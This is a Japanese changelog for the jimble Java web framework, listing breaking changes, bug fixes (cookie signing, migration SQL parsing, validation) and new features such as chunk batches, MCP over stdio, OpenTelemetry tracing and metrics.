| **`acceptJson()` が q 値つきの Accept を拾うようになりました**（D-11） | `application/json;q=0.9` も、並びの2つ目以降で前に空白があるもの（`text/html, application/json`）も、いままでは **false** でした（`,` で割った断片を丸ごと比べていたため）。**`q=0`（要らない）は false**、**`*/*` は今までどおり false** です（`*/*` を true にすると<b>ビューを返すルートが JSON を返す</b>ようになります）。JSON を求めていたのに画面が返っていた箇所があれば、そこの挙動が変わります |
| **一生呼ばれないルートを起動時に警告します**（F-R-13 / D-10） | `/users/{id}` と `/users/{userId}` を両方 GET で登録するような、<b>どんなリクエストでも他が先に当たる</b>ルートです。**既定は警告だけで、起動は止めません。**`server.strict_routes = true` にすると例外になります（CI ではこちらを推奨）。`/users/me` が `/users/{id}` より先に当たるような<b>正しい動きは警告しません</b> |
| **MQ のテーブルに列が1つ増えます**（NF-O-05 / D-126） | `traceparent varchar(64)`（null 可）。分散トレーシングで、**積んだところと処理したところを1本のトレースで繋ぐ**ために使います。`MqTables.install(...)` が起動時に当てるので手で流す必要はありませんが、**キューのテーブルに `ALTER` が1回走ります**。トレースを使わないアプリでは、この列はずっと null のままです。**アプリの内容（`data`）には触りません** |
| **`in()` / `not_in()` に空の一覧を渡すと例外になる**（F-D-07 / D-102） | いままでは `IN ()` という構文エラーの SQL を組み立てて DB に投げていた。**SQL を組み立てたところで `SqlBuildException`** にする。「空なら条件ごと外す」ことはしない（`in(空)` は「どれにも当たらない」、条件を外すと**全件**。取り違えると静かに全件消したり全件見せたりする）。空になりうるところは `if (ids.isEmpty())` で分けること |
| **ウィンドウ関数を `where` / `having` に書くと例外になる**（D-103） | `Dsl.rowNumber().over(...).eq(1)` は SQL の決まりで書けない。いままでは書けてしまい、**DB に投げるまで気づけなかった** |
| **バッチの登録が0件のまま `BatchRegistry.sync` を呼ぶと、`batch_master` の行が全部 `nothing` になる**（D-104） | いままでは0件のとき何もしなかったため、**最後の1つを消したときだけ行が `enable` のまま残って**いた。「1つも登録されていない = 全部消えた」に揃えた。**`sync` は登録を済ませてから呼ぶこと。**バッチを持たないアプリは呼ばないこと |
| **スケジューラを止めて抜けたバッチが、履歴に `canceled` として残ります**（F-B-06 / D-137） | いままでは **`completed`（完了）** として記録されていました。バッチは `isCancelOrder()` を見てループを抜けるのに、抜けたあとの判定が<b>親（スケジューラ）からの中断を見ていなかった</b>ためです。「途中で止めたのに完了になっている」履歴が出なくなります。**`doCancel()` と管理画面からの中断は、いままでどおり `canceled` です。**「スケジューラを止めたあとの履歴が `completed` であること」を確かめているテストがあれば落ちます |
| **サンプルの接続先を差し替える環境変数の名前が変わりました**（D-138） | `examples/` のサンプルは **`JIMBLE_SAMPLE_DB_*` / `JIMBLE_SAMPLE_PG_*`** を見ます（`JIMBLE_TEST_*` から変更）。**`JIMBLE_TEST_*` は jimble 本体のテスト（`jimble_test`）専用になりました。**いままでは同じ名前だったので、`dbTest` / `pgTest` の接続先を替えるつもりでこの環境変数を立てると<b>サンプルのマイグレーションが `jimble_test` へ流れ込み</b>、履歴が混ざって<b>jimble 本体のマイグレーションテストが落ちて</b>いました（しかも落ち方が「フレームワークの不具合」に見えます）。**サンプルを既定の接続先で動かしているなら影響はありません。**`JIMBLE_TEST_*` でサンプルの接続先を替えていた場合は、`JIMBLE_SAMPLE_*` に読み替えてください |
| **`insertBatch` に SQL の揃っていないビルダーを混ぜると `null` が返ります**（F-D-08 / D-141） | いままでは<b>先頭のビルダーの SQL だけを使い、残りのビルダーからはパラメータだけを取って</b>いました。`value()` を積む順が違うビルダーが混ざると、<b>例外も警告も無しに値が横にずれて入ります</b>（`amount` の列に `status` が入るなど）。これからは SQL を1本ずつ突き合わせ、違ったら `DB_998` を立てて `null` を返します。**戻り値を見ていないコードは、いままで壊れたデータを書いていた箇所で「書けていない」に変わります。**揃ったビルダーしか渡していないなら影響はありません。`executeBatch` は元から SQL を突き合わせています |
| **`FileUtil.FileMetaData` の `delimiter` と `charset` の中身が変わった**（D-116） | `delimiter` は tika の名前（`comma`）ではなく**区切り文字そのもの**（`,` / `\t` / `;` / `|`）を返します。`charset` は `Charset` の正式な名前（`UTF-8`。以前は小文字）です。画像・その他のときは `null` ではなく空文字を返します。`contentType` は**パラメータを落とした小文字**で返します |
| **HTTP クライアントが zstd を扱わなくなった**（D-121） | `Accept-Encoding` から `zstd` を外しました（gzip / deflate / br は変わりません）。展開に 2.9MB のライブラリが要り、**1行の分岐のためだけに抱えるには大きすぎた**ためです。名乗らなくなるので、まともなサーバは zstd で返してきません |
| **redisson の Rx / Reactive / LiveObject が使えなくなった**（D-121） | `redissonClient.reactive()` / `rxJava()` / `getLiveObjectService()` を呼ぶと `NoClassDefFoundError` になります。jimble はどれも使っておらず、**この3つのためだけに 13.5MB**（byte-buddy / rxjava / reactor-core / jodd-util）が付いてきていました。必要な場合は、それぞれのライブラリを自分の依存に足してください |
| **`IcuUtil.convertToHiragana(...)` が「ー」を残すようになった**（D-120） | いままでは `コーヒー` → **`こおひい`**、`サーバー` → `さあばあ` と、直前のかなの母音に開いていました（ICU の決まり）。これからは `こーひー` `さーばー` と<b>そのまま残ります</b>。`convertToKatakana` で往復すると元に戻ります。`ヶ` → `け`、`ヵ` → `か` は変わりません。あわせて、かなの変換のついでに起きていた**無関係な文字の Unicode 正規化**（チベット文字の合成、結合文字の並べ替え）が無くなりました |
| **`FileCharDetecter.detector(...)` の返す名前が変わった**（D-119） | `Charset.name()` の正式な名前を返します（`SHIFT_JIS` → `Shift_JIS`、`WINDOWS-1252` → `windows-1252`）。`Charset.forName(...)` に通す使い方なら影響しません。あわせて**言い切れないときは既定の文字コードを返す**ようになりました（純 ASCII や空のファイルに当てずっぽうを返しません） |
| **`Dialect` に `sqlSyntax()` が増えた**（D-114） | SQL の字面の決まり（文字列・識別子・コメントの見分け方）を返す。`jimble-db` の `MySqlDialect` / `PostgreSqlDialect` は対応済み。**自分で `Dialect` を実装している場合は追加が要る**（`SqlSyntax.MYSQL` / `SqlSyntax.POSTGRESQL` をそのまま返せます）。既定値を持たせなかったのは、黙って MySQL の読み方になるほうが危ないためです |
| **マイグレーションで1文も取り出せなかったら失敗にする**（D-114） | up や down が全部コメントだったとき、いままでは成功として通していた。down でこれが起きると<b>テーブルは残ったまま履歴だけ消える</b> |
| **適用済みのマイグレーション SQL の名前を変えると、起動時に止まる**（F-G-20 / D-113） | 適用済みはファイル名で覚えているので、`001_create_post.sql` を `001_create_post.mysql.sql` に変えると**別のファイルとして同じ SQL がもう一度流れる**（`Table 'post' already exists`）。**製品の接尾辞を落とした名前**でそれを見分けて止め、**履歴を付け替える `UPDATE` 文を出す**（中身も変わっていれば `hash` も）。`examples/blog` を使っている環境では、その `UPDATE` を流すか `blog_example` を作り直すこと |
| **`codegen` が `sql_cache` / `sql_cache_tag` / `rate_limit` を生成しなくなった**（D-68） | jimble が作るテーブルなのに除外一覧から漏れていて、**アプリのテーブル定義クラスとして生成されていた**（`rate_limit` は `io.jimble.web.ratelimit.RateLimit` と単純名がぶつかる）。これらのテーブルがある環境では `codegen` の出力が変わるので、**生成物をコミットしているなら流し直すこと** |

### 直した

| | |
|---|---|
| **`subs`（ぶら下げたサブ DB）の説明が逆だった**（F-D-14 / D-141） | `db.md`（日英）に「<b>こちらは接続を共有します</b>」「<b>トランザクションも共有されます</b>」と書いてありましたが、<b>どちらも逆</b>です。`subs` は<b>親とは別のプール</b>で、同じデータベースを指していても別の接続なので、親のトランザクションの中で `newSubDB` に書いても<b>一緒には戻りません</b>。あわせて、<b>`subs` にはマイグレーションも codegen も当たらない</b>こと（どこにも書かれていませんでした）、<b>`subs` が別のデータベースを指すならそれが先に在る必要がある</b>こと、<b>引数なしの `DBUtil.getDB()` は存在しない</b>こと（`getMainDB()` です）を直しました。`sql.md`（日英）の「<b>戻り値は件数のリスト</b>」も `insertBatch` には当てはまりません（採番値の `List<Long>` です）ので分けて書き、SQL を揃える必要も足しました。**コードは変えていません** |
| **テンプレートのドキュメントにレイアウト継承の記述が無かった**（F-W-08 / F-W-10 / D-140） | `view.md`（日英）に<b>枠の共有・部品・コメント</b>の節を足しました。レイアウトを共有する書き方は、これまで<b>ドキュメントにもサンプルにも1件もありませんでした</b>。あわせて<b>jte のコメントは `<%--` `--%>` である</b>ことを明示しました——`@*` `*@` は<b>コメントにならずそのまま出力され、しかも中に書いた `@template.` が実行されます</b>（レイアウトの中に自身の呼び出し例を書くと `StackOverflowError` になります。実際に踏みました）。`assets.md`（日英）も直しました：<b>そのまま真似できない例</b>（`test-assets` は `src/test/resources` にあります）、<b>「SPA / MPA も同じ」と読める記述</b>（登録されるルートの本数が違います。Asset は2本、SPA / MPA は4本）、<b>`AssetHandler` は `/assets` 自身には応えない</b>こと。**コードは変えていません** |
| **`isScheduler()` の説明が足りず、取り違えやすかった**（F-B-04 / D-139） | `AbstractBatch.isScheduler()` は「**このバッチがスケジューラそのものか**」で、<b>「スケジューラに載せるか」ではありません</b>。cron のつもりで `true` にすると `BatchRegistry.sync()` が飛ばすので<b>マスタに行ができず、スケジューラから見えないまま</b>になります。手で流せば動いて履歴も残るので、<b>気づきにくい壊れ方</b>です（サンプルを書いていて実際に踏みました）。javadoc に書き足し、cron で回すのに要るのは `cron()` を書くことだけだと明示しました。**コードの挙動は変えていません** |
| **集計を条件にすると、左辺の消えた SQL が組み上がっていた**（F-D-09 / D-135） | `HAVING SUM(...) >= ?` を組む道が無く、無理に組むと <b>`HAVING ( >= ?)` という壊れた SQL が例外も警告も無しに出来上がって</b>いました。つまり<b>集計に対する `having` は一度も書けたことがありません</b>でした。これからは `Dsl.sum(Request.amount).ge(500_000L)` と、<b>列のときと同じ形</b>で書けます（`CASE` の条件にも置けます）。**足したのは比較の9つだけ**です（`eq` / `not` / `gt` / `lt` / `ge` / `le` / `between` / `is_null` / `is_not_null`）。**既存のメソッドのシグネチャは1つも変えていません**（公開済みの jar との互換性はそのままです）。組み上がる SQL の字面も変わりません |
| **空のまま送られた入力欄が、必須の検証を素通りしていた**（F-V-07 / D-133） | `<input name="title">` を<b>空のまま送ると</b>、値が「空文字」ではなく<b>「空のリスト」</b>として届いていました。`required()` / `empty()` が見るのは「null か、空の文字列か」なので、<b>どちらにも当たらず通ってしまいます</b>。これからは空文字として届きます。**「空で送った」と「そもそも送っていない」の区別は残ります**（送っていない項目はキーごと届かないので、`PATCH` で「送った項目だけ変える」書き方は変わりません） |
| **検証に落ちたときに、入力値が返ってきていなかった**（F-W-09 / D-133） | `ValidationExecutor` は落ちたときに `putForm` で入力値を保持していましたが、<b>その値は応答にもテンプレートにも出てきませんでした</b>（誰も読まないフィールドに入っていました）。ドキュメントには最初から「入力値も一緒に返る」と書いてあったので、実装をそちらに合わせました。<b>422 の本文に、送られてきた項目がそのまま載ります</b>。`putForm` / `setForm` を自分で呼んでいる場合も同じで、入れた値が応答に載るようになります |
| **Cookie と Flash に日本語を入れると化けていた**（D-132） | `flash().put("message", "登録しました")` のような値が、<b>例外も警告も出ないまま `????` になってブラウザへ届いて</b>いました（HTTP のヘッダは ASCII なのに、値をそのまま書いていたためです）。これからは percent-encode して送り、受け取るときに戻します。**`sid` と `csrf_token` は元から ASCII なので影響ありません。****署名つき Cookie の見た目も変わりません**（`|` も `=` も `+` もそのまま通します）。<b>1つだけ直しようのないものがあります</b>：すでにブラウザにあって、<b>値に `%` が入っている Cookie</b>は、版を上げたあと一度だけ読み違えます（`%41` が `A` になる。次に書き直された時点で直ります）。アプリが `%` を含む値を Cookie に入れている場合はご注意ください |
| **DB が読み込めていないと、DB の話をしない例外で落ちていた**（F-X-05 / D-130） | `DBUtil.load` は<b>繋がらなくても例外を投げず、原因をログに出して `false` を返します</b>。その戻り値を見ずに先へ進むと、サーバーは起動してしまい、最初のリクエストで `NullPointerException: Cannot read field "conf" because "dbSource" is null` になっていました（<b>本当の原因は何十行も上のログにあります</b>）。これからは `DBUtil.getMainDB()` / `getDB(名前)` が<b>取り出したその場で</b>、どの DB の話か・何を直せばいいかを書いた `IllegalStateException` で落ちます。`DBUtil.load` そのものの戻り値は変えていません（`db` の設定が無ければ `true`）。**呼ぶ側で戻り値を見てください**——`db.md` / `pitfalls.md` と `examples/blog` を直しました |
| **`cookie.secret` を設定すると Cookie セッションが丸ごと効かなくなっていた**（F-S-08 / D-128） | セッションの Cookie を<b>署名せずに</b>書いていたのに、受け取り側は<b>すべての Cookie の署名を検証して、落ちたものを捨てる</b>。つまり署名鍵を設定した瞬間に `session.store = "cookie"` が動かなくなっていました。<b>例外もログも出ず、「保存したのに次のリクエストで消えている」だけ</b>が残る形です。署名も通すようにしました（大きさの上限も署名を含めて見ます） |
| **Cookie セッションの有効期限を、中身を見ずに延ばしていた**（D-128） | 読めなくなった Cookie も、踏まれるたびに寿命が更新されて<b>永久に残り続けて</b>いました。読めるものだけ延ばします |
| **ドキュメントが署名検証をすり抜けるコードを教えていた**（D-128） | `session-security.md` が「読むときは `unsignCookie("名前")`。改ざんされていたら `null`」と書いていましたが、<b>`unsignCookie()` は署名を検証しません</b>（返るのは受信した生の値で、無いときは `null` ではなく空文字）。正しくは `cookie("名前")` です。日英とも直しました。**コードは変えていません** |
| **`jimbleRun` を止めて動かし直すと、次のビルドが起動しない**（D-101） | helidon が起動のときに JVM 全体の直列化フィルタを張る。`jimbleRun` はアプリを Gradle デーモンの中で動かす（D-77）ので、**フィルタがデーモンに残り**、次のビルドが `Couldn't populate class org.gradle.api.services.BuildServiceParameters$None > filter status: REJECTED` で落ちていた。`jimbleRun` のあいだだけ `helidon.serialFilter.missing.action = IGNORE` にする。**本番の挙動は変わらない** |
| **マイグレーション SQL の切り分けが、製品にかかわらず MySQL の読み方だった**（F-G-05 / D-114） | バックスラッシュを常にエスケープとして読むので、PostgreSQL の `insert into t values ('c:\');` で**文字列が閉じず、後ろの SQL が全部1文にくっついて**いた。文字列・識別子・コメントの見分け方を方言に聞くようにした（`Dialect.sqlSyntax()`）。`#` の行コメント（MySQL だけ）、`--` のあとの空白（MySQL は要る）、ドル引用符 `$tag$ ... $tag$`（PostgreSQL の関数の本体・`DO` ブロック）、入れ子のブロックコメント（PostgreSQL）も読み分ける |
| **行コメントを書くと、そこから先の SQL が全部コメントになっていた**（D-114） | 読んだ直後に改行を空白へ潰していたので、`--` や `#` が**行末で終わらなかった**。潰すのは**ハッシュを取るときだけ**にした（潰し方は変えていないので、適用済みのハッシュは変わりません）。コメントだけになった断片は捨てます（MySQL の `/*! ... */` は実行されるコメントなので捨てません） |
| **SPA を `/` に置くとトップページだけ 404** | `"/*"` はセグメントが0個の `/` に当たらないのに、`/` 自身を登録していなかった。`/any` は 200 で返るので気づきにくかった |
| **`in` の空一覧が JSON の `where` からだと素通りしていた** | `{"where": {"site": {"id|in": []}}}` が `IN (NULL)` になり、**例外もエラーも出ずに 0 件**（`not_in` なら本来の全件が 0 件）。`in(null)` も同じく落とすようにした |
| **エラーハンドラが送信してから落ちると、後続のエラーハンドラが走っていた** | 「送信済みなら以降は実行しない」の判定を `catch` で飛ばしていた |
| **ドキュメントだけでアプリを1本作れなかった**（`docs/docs-only-trial.md`） | ドキュメントと Maven Central の 0.2.0 だけでアプリを作る実地確認をしたところ、**そもそも始められませんでした**（依存の座標も動くビルドファイルもサイトに無い）。日英 35 ページずつに次を入れました：**そのまま動く `settings.gradle.kts` / `build.gradle.kts` の全文**とモジュールの表、リポジトリ URL、**「サイトは開発中の版に追従している」の明示と 0.2.0 に無い節の印**、`getString` / `getStringOptional` の説明の訂正（逆でした）、**`context.request()` から直接は読めない**、`DBUtil.load(...)` を DB のページに、クラスの置き場所の表、`gradle wrapper --gradle-version`。**フレームワークのコードは変えていません** |
| **依存の一覧が GitHub に一度も登録できていなかった**（NF-S-07 / D-118） | `dependency-submission` が9回とも失敗していた。原因はワークフローではなく<b>リポジトリの設定で Dependency graph が無効</b>だったことで、`The Dependency graph is disabled for this repository` は**ログ本文ではなく Annotations にしか出ない**ため、最後まで読んでも成功したようにしか見えなかった。設定を有効にして通した。ワークフローの先頭にこの前提を書いた |
| **GitHub Actions の action を上げた**（D-118） | Node 20 の非推奨警告を消すため、`actions/checkout` を v7、`actions/upload-artifact` を v7、`actions/setup-java` を v5 に。**`gradle/actions` は v5 で止めた**（v6 はキャッシュが MIT ではない非公開コンポーネントになり、使うと Gradle の Terms of Use への同意になる）。Dependabot が毎週 v6 を出してこないよう `ignore` を入れ、上限を 3 から 5 に上げた |
| **commonmark を 0.26.0 → 0.30.0 に上げた**（D-123） | 壊れる変更はありません。病的な入力に対する<b>スタックオーバーフローと二次関数的な遅さの修正</b>が入り、表のセル数（100 万）と入れ子の深さ（100）に既定の上限が付きました。**ドキュメントサイトの全 70 ページを新旧で描き比べて、生成される HTML が 1 byte も違わない**ことを確認しています |
| **依存を棚卸しして 21.5MB 減らした**（NF-L-01 / D-121） | アプリ1本の実行時クラスパスが **39.5MB / 102 jar → 18.0MB / 86 jar** になりました。`guava`・`commons-validator`（＋古い4本）・`commons-text`・`aircompressor` を外し、redisson の使っていない枝（byte-buddy / rxjava / reactor-core / jodd-util）を切りました。**置き換えたものはすべて、置き換える前と突き合わせて答えが変わらないことを確かめてあります**（IP 判定 54 万件、公開サフィックス 33 万件、XML エスケープは全文字、SipHash 9 万件）。`SipHash` の値は DB に入っているので、**1 bit も変えていません** |
| **`UrlUtil.isIPUrl` が IPv6 の URL で true を返すようになった**（D-121） | `http://[::1]/` のホストは `URI.getHost()` が **`[::1]` と角かっこ付きで返す**ため、判定に渡す前に外しておらず、**IPv6 では一度も true になっていませんでした** |
| **`icu4j` を外した**（NF-L-01 / D-120） | `IcuUtil` の4つの変換（ひらがな⇄カタカナ、全角⇄半角）を自前の表にしました。**14.5MB の依存が 12KB のクラス1つになります**（実行時クラスパスの単独最大でした）。ICU が返していたものと **129 万通りを突き合わせて**あり、上の「ー」の件以外は 1 文字も変わりません（`IcuUtilTest`）。半角カナの取り込み、濁点の合成、`㋐` → `ア`、`㌀` → `アパート` もそのままです |
| **`juniversalchardet` を外した**（NF-L-01 / D-119） | 文字コードの判定を tika に寄せました。tika の判定器は CSV のために入れている `tika-parser-text-module` が連れてくるので、**依存は増えません**（Apache-2.0）。**245KB と MPL-1.1 / GPL-3.0 / LGPL-3.0 のトリプルライセンスが1本減ります。**94 ファイルで突き合わせて、**実寸のファイルでは答えが変わらない**ことを確かめてあります（`FileCharDetecterTest`）。**BOM は自前で読みます**（UTF-8 / UTF-16 / UTF-32）。tika の判定器は<b>クラスパスに jar が並ぶ順しだいで BOM を無視する</b>ためです（D-122）。ICU4J も測りましたが、短い日本語に弱いので採っていません |
| **ドキュメントの食い違い 3 件** | `execution.md`「送ったら止まる」で `after` も止まると書いていた（`after` と `onComplete` は `finally` にあるので必ず通る）／`config.md` の `migration.on_startup` の既定を `false` と書いていた（実際は `"auto"`）／`deploy.md` の起動ログ例が jar の外の conf を「クラスパスより優先」と書いていた（jimble はクラスパスしか見ない） |

### 足した

| | |
|---|---|
| **サンプル7本目：DB の込み入った話**（N-3 / D-141） | `examples/approval-data` を足しました（**データベースを2つ・参照用の接続・ぶら下げたサブ DB・トランザクション・キャッシュ・分散ロック・`DBValue`・コードマイグレーション・一括登録**）。**これで7本そろい、N-3 は完了です。**主題は<b>トランザクションで守れる範囲</b>で、承認（申請の状態＋通知）は同じ DB なので囲えますが、<b>監査ログは別のデータベースなので囲えません</b>——だから確定したあとに書きます。逆にすると「承認は戻ったのに承認したというログだけ残る」になります。<b>jimble は分散トランザクションをやりません</b>ので、2つの DB にまたがる以上どちらかは諦める、という形をそのまま置いてあります。「サブ DB」の2つの意味（**トップレベルをもう1本**と**親の `subs`**）も両方書いてあります——<b>後者にはマイグレーションも codegen も当たりません</b> |
| **サンプル6本目：画面を返す**（N-3 / D-140） | `examples/approval-pages` を足しました（**jte のレイアウト継承と部品化・静的配信・SPA・MPA・リバースプロキシ**）。<b>DB を使わない</b>ので `./gradlew :examples:approval-pages:run` だけで起動します。<b>`@template.` の実例はリポジトリ初</b>です——これまでの jte は9枚とも単独の完結 HTML で、レイアウトを共有していませんでした。リバースプロキシの転送先も同じプロセスの別ポートに立ててあるので、<b>`X-Forwarded-*` が足されて `Host` が張り替わる</b>ところが転送先の目から見えます |
| **サンプル5本目：時間のかかる仕事**（N-3 / D-139） | `examples/approval-jobs` を足しました（**バッチ・cron・キュー・リトライ・デッドレター・チャンクバッチ**）。<b>失敗する道を実際に通す最初のサンプル</b>です——`examples/blog` の MQ は必ず成功するので、リトライもデッドレターも一度も動いたことがありませんでした。積むときに `fail_until` を入れると<b>その回数まで落ちて、やり直されて、最後に `dead` になる</b>ところが目で見えます。`dead` になった行は<b>フレームワークが掃除も再投入もしない</b>ので、`GET /dead` と `POST /dead/retry` をアプリ側で1画面ぶん書いてあります。**入口が3つ**（Web / バッチ / スケジューラ）あり、どれも同じ `Bootstrap.load()` を通ります |
| **一定件数ずつ読んでまとめて書くバッチ**（`AbstractChunkBatch`。F-B-12 / D-137） | `reader()` で1件ずつ読み、`process()` で加工し、`chunkSize()` 件たまったら `write()` でまとめて書きます。**1かたまりが1トランザクション**で、書き終わるたびに確定します。100万件を1つのトランザクションで抱えません。途中で落ちたら<b>そのかたまりだけ戻して全体を失敗</b>にし、どこまで確定したかを実行履歴に残します。かたまりの切れ目で中断を見るので、長いバッチでも安全に止まります。進み具合（`batch_history.execute_info`）を **`batch.progress_seconds`（既定 5 秒）ごとに書き換える**ので、走っている最中に「いま何件目か」が管理画面から見えます。**既存の `AbstractBatch` は何も変わりません**（継承先を選べます）。読み方は `KeyPagingReader`（キー順のページング）を勧めます——カーソルは開いている間ずっとコネクションを1本押さえるためです。`batch.md`（日英）に節を足しました |
| **サンプル4本目：動いている中を見る**（N-3 / D-136） | `examples/approval-ops` を足しました（**ヘルスチェックとグレースフルシャットダウン・メトリクス・トレース・流量制限・Bot ブロック・内部呼び出し**）。<b>DB を使わない</b>ので `./gradlew :examples:approval-ops:run` だけで起動します。`BotBlocker` / `Metrics.snapshot()` のルート / `JimbleOtel.install` / `dispatcher().call(...)` / `rateLimit` は<b>アプリのコードとしては初の実例</b>です |
| **サンプル3本目：たくさんの中から探す**（N-3 / D-134） | `examples/approval-list` を足しました（**ページング・JOIN・絞り込み・集計・条件付き集計・CSV の書き出し・SQL 結果キャッシュ**）。`Paging` / `groupBy` / `ScopeCache` / `Column#urlPathPlaceholder` を<b>サンプルで初めて通しています</b>（どれも実例がありませんでした） |
| **サンプル2本目：入力を確かめる**（N-3 / D-133） | `examples/approval-forms` を足しました（**バリデーション・明細のネストパラメータ・下書きと提出で必須が変わる・添付・生成した型付きアクセサ**）。<b>生成された `AbstractXxxData` を実際に使う最初のサンプル</b>です（いままで生成はされていて、誰も使っていませんでした） |
| **機能ごとのサンプルを置き始めました**（N-3 / D-132） | `examples/approval-auth` を足しました（**ログイン・セッション・ルート属性による認可・CSRF・パスワード照合・Basic 認証**）。題材は「社内の申請・承認」で、以降のサンプルも同じ題材から機能ごとに切り出します（全7本の予定。`docs/design-n3.md`）。**1本ずつ単体で完結します**——テーブルもマイグレーションも設定も各アプリが自分で持つので、<b>1本開けば真似できます</b>。**PostgreSQL 単独**です（方言の両対応は `examples/blog` が引き続き担保します）。`examples/blog` はそのまま残ります |
| **アクセスログを切れるようになった**（NF-O-02 / D-130） | `server.access_log = false` で、1行も出さなくなります（**既定は `true` のままです**）。**1リクエストの割り当ての約4割がここ**（約 8,100 byte のうち約 3,400 byte。測るたびに数十 byte 動く）で、切ると秒あたりの本数が変わります（10 コアの Mac・8接続で 52,537 → 57,030 rps。<b>約 8%</b>）。**台によりますので、切る前に自分の台で測ってください**（`jimble-load/load.sh` が出す版と出さない版を並べて測ります）。行を組み立てる仕事も、ボット判定（User-Agent の照合）も止まります。**メトリクスとトレースは残ります。**<b>切ると、後から「あのとき何が起きたか」を調べる手段が無くなります</b>——500 が出ていたことも、誰がどのパスを叩いたかも残りません。前段（ロードバランサや nginx）が同じ内容を残していて、かつ実測して足りないと分かったときだけにしてください |
| **署名・暗号の鍵を、止めずに入れ替えられるようになった**（NF-S-09 / D-128） | 新しい鍵を `secret` に、いままでの鍵を `previous_secrets` に書きます。**書くのは常に `secret`、読むときだけ `previous_secrets` も試します。**<b>誰もログアウトしません。</b>古い鍵で読めたら<b>その場で新しい鍵で書き直す</b>ので、アクセスしてきた人から順に入れ替わります（`sid` と `csrf_token` は枠組みが書き直し、アプリが書いた Cookie は `cookies().isStale(名前)` で見て自分で書き直します——有効期限は書いた側にしか分からないためです）。**いつ古い鍵を捨ててよいかはメトリクスで分かります**（`cookie.stale_secret` / `session.stale_secret`。これが増えなくなったら捨てられます）。起動ログにも本数が出ます。<b>`cipher.key` と `hash.password.pepper` は対象外です</b>——作った値が DB に残り、書き直せるのが<b>ログイン成功時だけ</b>なので、休眠ユーザーがいる限り古い鍵を捨てられません（アプリ側の手順をドキュメントに載せました） |
| **鍵が無いことを起動時に言うようになった**（F-S-08 / D-128） | `cookie.secret` が空だと<b>署名が丸ごと効かない</b>のに、例外も出ず Cookie は普通に読み書きできるので気づけませんでした。`session.store = "cookie"` なのに `session.secret` が空のときも言います。**止めはしません**（手元で動かすだけのときに鍵を強制すると「とりあえず動かす」ができなくなるため）。`examples/blog` にも署名鍵を入れました |
| **MCP を標準入出力でも動かせるようになった**（F-MCP-12 / D-127） | `McpStdio.run(app, app.mcp().registry())` の1行です。HTTP を立てず、クライアントにプロセスを起こしてもらう形で会話します。**ポートは開きませんがルート表は組む**ので、すでにある API をそのまま出す `RouteTool` も `before` の認証も、HTTP のときとまったく同じに効きます。仕様は「**標準出力に MCP のメッセージ以外を書いてはならない**」と決めていて、ログが1行混ざるだけでクライアントは接続を切ります。そこで**本物の標準出力は `McpStdio` だけが持ち、`System.out` は標準エラーに差し替えます**——気をつけて避けるのではなく、書けなくします。出力は端末の文字コードに関係なく **UTF-8** です（`LANG` が決まっていないコンテナで、日本語が全部 `?` になって出るのを防ぐため） |
| **変わったことをクライアントに知らせられるようになった**（F-MCP-13 / D-127） | クライアントが `subscriptions/listen` で購読し、アプリは変わったところで `McpNotify.resourceUpdated("blog://posts/1")` と1行呼びます。**頼まれた URI にしか届きません。**HTTP なら SSE、stdio なら同じ標準出力に流れます。**流せるのはリソースの2つだけ**です（ツールとプロンプトは起動時に明示登録するので、動いているあいだに増えも減りもしません。「対応している」と答えて一生届かないほうが困るので、`toolsListChanged` は `acknowledged` に入れません） |
| **一覧が多いときにページに分かれるようになった**（F-MCP-14 / D-127） | `params.cursor` で受け、`result.nextCursor` で返します。**既定は 100 件**なので、それ以下しか登録していないアプリの応答は今までと変わりません（`mcp.page_size` で変えられます）。**読めないカーソルは `-32602` で断ります**——黙って先頭に戻すと、クライアントは同じページを永遠に読み続け、しかもエラーが1つも出ません |
| **`server/discover` に応えるようになった**（F-MCP-16 / D-127） | 仕様が「サーバーは実装しなければならない」と定めているのに**入っていませんでした**。話せる版と、そのサーバーが何を持っているかを返します。**この呼び出しにだけは版のヘッダが要りません**（版を知るための呼び出しに版を要求すると、初めて繋ぐクライアントは何もできません） |
| **分散トレーシングが使えるようになった**（NF-O-05 / D-126） | `jimble-otel` を依存に足して、起動時に `JimbleOtel.install("my-app", "http://localhost:4318")` と1行書くだけです。**HTTP リクエスト・SQL 1文・MQ の積みと処理・バッチ1回**に自動で区間が付き、入ってきた `traceparent` は引き継ぎ、jimble の HTTP クライアントから出るときも自動で付きます。**MQ も繋がります**——積んだリクエストと、何分もあとに別のプロセスで動いた処理が1本のトレースになります。ログには `trace_id` / `span_id` が入ります（**実行 ID の形は変えていません**）。送り先は OTLP（Collector / Jaeger / Grafana Tempo など） |
| **使わないアプリの容量は1 byte も増えません**（NF-L-01 / D-126） | `jimble-core` が持っているのは口（`Tracer` / `Span` / `Tracing`）だけで、OpenTelemetry の実体は `jimble-otel` にあります。登録していないあいだ、`Tracing.start(...)` の費用は**静的な変数を1つ読んで分岐するだけ**で、**1 回あたり 0 byte**です（ベンチマークと同じ測り方で確かめています）。1リクエストあたりの割り当ては 7,966 → 7,993 byte（+27 byte）に収まりました |
| **`jimble-otel` は 0.88MB**（NF-L-01 / D-126） | OpenTelemetry をそのまま入れると 4.2MB になります（既定の送信器 okhttp が okhttp 851KB ＋ okio 374KB ＋ **kotlin-stdlib 1.7MB** を連れてくるため）。**JDK の `HttpClient` を使う送信器（20KB）に差し替え**、トレースしか出さないので `sdk-metrics` と `sdk-logs` も外しました。削りすぎていないことは、**OTLP を受ける口を立てて実際に送り、届いた中身を見るテスト**で確かめています（コンパイルだけでは分かりません） |
| **メトリクスが取れるようになった**（NF-O-04 / D-124） | `Metrics.snapshot()` が、リクエスト数・レイテンシの分布・接続プールの使用数・MQ の件数をまとめて返します。**`/metrics` のルートは生やしません。**外に晒すかどうかは認証も公開範囲もアプリの都合なので、`get("/metrics", c -> c.response().json(Metrics.snapshot()))` と1行書いてください（ヘルスチェックを持たないのと同じ理由です）。**分布は固定バケット**なので、何件入れてもメモリは増えません（そのぶんパーセンタイルはバケットの境目までしか言えません）。**レイテンシの名前は `GET /posts/{id}` のようなルートの型**で、生のパスは使いません（`/aaa` `/aab` … と叩かれるだけで名前が無限に増えるため。名前は 1000 種類が上限で、超えたら1回だけ警告して捨てます）。**MQ の滞留数だけは自動で登録しません**（1回 SQL が要るので、`Metrics.snapshot()` が DB を触ることになる。**DB が詰まっているときに限ってメトリクスも取れなくなる**のを避けるため）。要るときは `Metrics.gauge("mq.notice.pending", () -> queue.pendingCount())` と書いてください |
